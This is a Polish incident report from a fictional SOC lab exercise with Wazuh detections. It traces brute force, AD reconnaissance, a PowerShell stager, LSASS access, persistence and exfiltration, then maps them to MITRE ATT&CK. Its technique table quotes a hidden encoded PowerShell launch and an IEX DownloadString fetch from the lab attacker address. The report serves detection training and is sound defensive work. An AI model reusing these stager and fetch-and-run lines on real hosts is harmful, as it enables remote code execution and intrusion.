# Raport z incydentu — INC-LAB-001 (przykład na fikcyjnych zdarzeniach)

> **Ćwiczenie, nie prawdziwy incydent.** Wszystkie zdarzenia, hosty, konta
> i adresy są fikcyjne i należą do labu `soclab.local`. Alerty pochodzą
> z odtworzenia scenariusza na managerze Wazuh 4.7.5 w kontenerze
> ([docs/05-incident-scenario.md](../docs/05-incident-scenario.md),
> dowód: [docs/evidence/inc-lab-001-2026-12-15.json](../docs/evidence/inc-lab-001-2026-12-15.json)).
> Nie było agenta Windows, Sysmona, AD ani ataku. Czasy reakcji SOC poniżej są
> częścią ćwiczenia, nie pomiarem. Układ jak w
> [szablonie](incident-report-template.md).

## 0. Metadane

| Pole | Wartość |
|---|---|
| **Identyfikator** | `INC-LAB-001` |
| **Tytuł** | Przejęcie konta na WS01 po brute force z Kali, C2 i eksfiltracja do Kali |
| **Data wykrycia (fabuła)** | 2026-11-20 20:01 UTC (`100110`) |
| **Severity** | high |
| **Status** | closed (ćwiczenie) |
| **Analityk** | ćwiczenie portfolio |

## 1. Streszczenie

Host Kali w labie (192.168.30.30) odgadł hasło SSH konta `vagrant` na
`wazuh-srv`, a następnie hasło konta `akowalska` przez SMB na `ws01`. Na `ws01`
wykonał rozpoznanie AD, uruchomił stager PowerShell łączący się z Kali, otworzył
pamięć `lsass.exe`, dodał trwałość w kluczu `Run` i wysłał archiwum
`loot.zip` serią połączeń do Kali. Wazuh wygenerował alerty eskalacyjne
(level ≥ 13) dla każdego etapu od przejęcia konta. W ćwiczeniu host odizolowano,
a konta zresetowano.

## 2. Klasyfikacja MITRE ATT&CK

| Taktyka | Technika | Reguła | Obserwacja |
|---|---|---|---|
| Credential Access | T1110.001 | `100110`, `100120` | 8 prób SSH, 10 × EID 4625 z 192.168.30.30 |
| Initial Access / Persistence | T1078 | `100111` | udane logowanie SSH `vagrant` po brute force |
| Discovery | T1087.002 | `100297` | `whoami /groups`, `net group "Domain Admins" /domain` na ws01 |
| Execution | T1059.001, T1027 | `100212` | `powershell.exe -NoP -sta -NonI -W Hidden -Enc ...` |
| Command and Control | T1105, T1071.001 | `100214`, `100299` | `IEX` + `DownloadString('http://192.168.30.30:8080/...')` |
| Credential Access | T1003.001 | `100210` | `C:\Tools\dumper.exe` → `lsass.exe`, GrantedAccess 0x1410 |
| Persistence | T1547.001 | `100240` | `...\CurrentVersion\Run\Updater` |
| Collection / Exfiltration | T1560.001, T1041 | `100232`, `100231` | `C:\Windows\Temp\loot.zip`, 20 połączeń `7z.exe` do 192.168.30.30:8080 |

## 3. IoC (fikcyjne, tylko lab)

| Typ | Wartość |
|---|---|
| Źródłowy / docelowy IP | 192.168.30.30 (rola Kali), port 8080 |
| Konta | `vagrant` (wazuh-srv), `SOCLAB\akowalska` (ws01) |
| Pliki | `C:\Tools\dumper.exe`, `C:\Windows\Temp\loot.zip`, `C:\Users\akowalska\AppData\Roaming\update.exe` |
| Rejestr | `HKU\S-1-5-21-123-456-789-1001\Software\Microsoft\Windows\CurrentVersion\Run\Updater` |

## 4. Timeline (UTC, czas fabuły)

| Czas | Host | Alert | Level | Interpretacja |
|---|---|---|---|---|
| 20:01 | wazuh-srv | `100110` | 12 | brute force SSH z zakresu Kali |
| 20:02 | wazuh-srv | `100111` | 14 | sukces po brute force — konto `vagrant` przejęte |
| 20:05 | ws01 | `100120` | 11 | brute force SMB na `akowalska` z tego samego adresu |
| 20:08 | ws01 | `100297` × 2 | 13 | rozpoznanie AD na hoście po brute force — konto przejęte |
| 20:12 | ws01 | `100212`, `100214`, `100299` | 11, 12, 14 | stager PowerShell, C2 do Kali |
| 20:15 | ws01 | `100210` | 14 | dostęp do pamięci LSASS |
| 20:17 | ws01 | `100240` | 9 | trwałość w kluczu `Run` |
| 20:20 | ws01 | `100232` | 6 | archiwum w `C:\Windows\Temp` |
| 20:21 | ws01 | `100231` | 12 | archiwum + 20 połączeń do Kali — eksfiltracja |

Kontrole z tego samego przebiegu: rozpoznanie na `dc01` (krok K7) dało tylko
`100250`, więc `dc01` nie jest objęty incydentem na podstawie tych alertów.

## 5. Analiza

1. Eskalację uzasadnia już `100111`: sukces logowania z adresu, który
   przed chwilą zgadywał hasła.
2. Pivot po `192.168.30.30` łączy SSH na `wazuh-srv` z `100120` na `ws01`.
3. Pivot po `agent.name: ws01` od 20:05 pokazuje pełny łańcuch do eksfiltracji.
4. Czego alerty **nie** mówią: czy zrzut LSASS się udał, co było w
   `loot.zip` i ile danych wyszło. W prawdziwym incydencie potrzebne byłyby
   artefakty z hosta (pliki, pamięć) i logi odbiornika.

## 6. Działania (ćwiczenie)

| Etap | Działanie |
|---|---|
| Containment | odłączenie `ws01` od sieci host-only, blokada 192.168.30.30 |
| Eradication | usunięcie `Run\Updater`, `update.exe`, `dumper.exe`, `loot.zip`; reset `akowalska`, `vagrant` i kont uprzywilejowanych |
| Recovery | odtworzenie `ws01` (`vagrant destroy ws01 && vagrant up ws01`) |

## 7. Lessons learned

- Przed tym ćwiczeniem `100297`, `100299`, `100230` i `100231` nie strzelały na
  managerze 4.7.5 mimo zielonej walidacji statycznej. Reguły korelacyjne
  trzeba testować sekwencją zdarzeń na prawdziwym silniku.
- `100297` daje alert na każde polecenie rozpoznania po brute force; przy
  dłuższym rozpoznaniu będzie wiele alertów tego samego typu.
- Połączenia PowerShella liczą się do `100299`, ale nie do `100230`
  (eksfiltracja przez PowerShell nie zbuduje `100231`).
